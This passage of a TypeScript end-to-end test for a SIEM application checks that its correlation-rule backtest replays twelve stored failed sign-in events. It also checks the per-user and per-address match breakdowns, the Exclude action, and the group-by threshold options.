    const stored = async () => Number((await pool.query(`SELECT count(*)::int n FROM security_logs WHERE tenant_id=$1 AND message LIKE $2`, [tenantId, `%${tag}%`])).rows[0].n);
    for (let i = 0; i < 40 && (await stored()) < 12; i++) await sleep(250);
    ok((await stored()) === 12, `twelve failed sign-ins are stored  [${await stored()}]`);
    const body = (conds: any[], extra: Record<string, unknown> = {}) => {
      const r = uiRule(`bt ${S}`, conds, extra);
      return { rule: { id: null, name: r.name, conditions: r.conditions, ruleLogic: r.ruleLogic, timeWindowMinutes: 5, severity: "medium" }, days: 1 };
    };
    const base = [{ field: "message", operator: "contains", value: tag }];
    const bt = await ui("POST", "/api/siem/correlation-rules/backtest", body(base));
    const by = Object.fromEntries((bt.json?.matchBreakdown ?? []).map((b: any) => [b.field, b]));
    ok(bt.status === 200 && bt.json?.matchingEvents === 12, `the unsaved rule replays over them  [${bt.status}, ${bt.json?.matchingEvents} matches]`);
    ok(by.user?.distinct === 4 && by.user?.top?.[0]?.value === `svc_${tag}` && by.user?.top?.[0]?.count === 9 && by.user?.top?.[0]?.pct === 75,
      `the breakdown names the account behind most of them  [${by.user?.top?.[0]?.value} ${by.user?.top?.[0]?.pct}% of ${by.user?.distinct} users]`);
    ok(by.sourceIp?.distinct === 4 && by.sourceIp?.top?.[0]?.value === "198.51.100.200", `…and the address  [${by.sourceIp?.top?.[0]?.value}]`);
    ok(Array.isArray(bt.json?.groupByOptions) && bt.json.groupByOptions.length === 0, "a single-event rule is offered no group-by options");
    // The "Exclude" button: the same rule with user ≠ that account.
    const ex = await ui("POST", "/api/siem/correlation-rules/backtest", body([...base, { field: "user", operator: "not_equals", value: `svc_${tag}` }]));
    ok(ex.json?.matchingEvents === 3 && !(ex.json?.matchBreakdown ?? []).find((b: any) => b.field === "user")?.top?.some((t: any) => t.value === `svc_${tag}`),
      `excluding that value leaves the other three  [${ex.json?.matchingEvents} matches]`);
    // A rule that counts: five in five minutes, all together vs per user vs per address.
    const th = await ui("POST", "/api/siem/correlation-rules/backtest", body(base, { threshold: 5 }));
    const opt = Object.fromEntries((th.json?.groupByOptions ?? []).map((o: any) => [String(o.field), o]));
    ok(opt.null?.current === true && opt.null?.firings === th.json?.wouldHaveFired && opt.null?.firings >= 1, `as written (all together) it fires  [${opt.null?.firings}]`);
    ok(opt.user?.firings === 1 && opt.sourceIp?.firings === 1, `counted per user or per address it fires once — for the one account that reached five  [user ${opt.user?.firings}, sourceIp ${opt.sourceIp?.firings}]`);
    const quiet = await ui("POST", "/api/siem/correlation-rules/backtest", body([...base, { field: "user", operator: "not_equals", value: `svc_${tag}` }], { threshold: 3 }));
    const qo = Object.fromEntries((quiet.json?.groupByOptions ?? []).map((o: any) => [String(o.field), o]));
    ok(qo.null?.firings === 1 && qo.user?.firings === 0, `three people failing once each: together that is "three failures", per user it is nothing  [together ${qo.null?.firings}, per user ${qo.user?.firings}]`);
    const page = src("client/src/pages/correlation-rules.tsx");
    ok(/backtest-breakdown/.test(page) && /btn-backtest-exclude-/.test(page) && /btn-backtest-use-groupby-/.test(page) && /retuneFromBacktest/.test(page),
      "the backtest dialog shows both, with Exclude and Use for the rule being edited");
  }
} catch (err: any) {
  ok(false, `the run completed without throwing  [${err?.stack ?? err}]`);
} finally {
  await cleanup();
  await new Promise<void>((r) => server.close(() => r()));
}

console.log(`\nbuilders-work-end-to-end: ${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
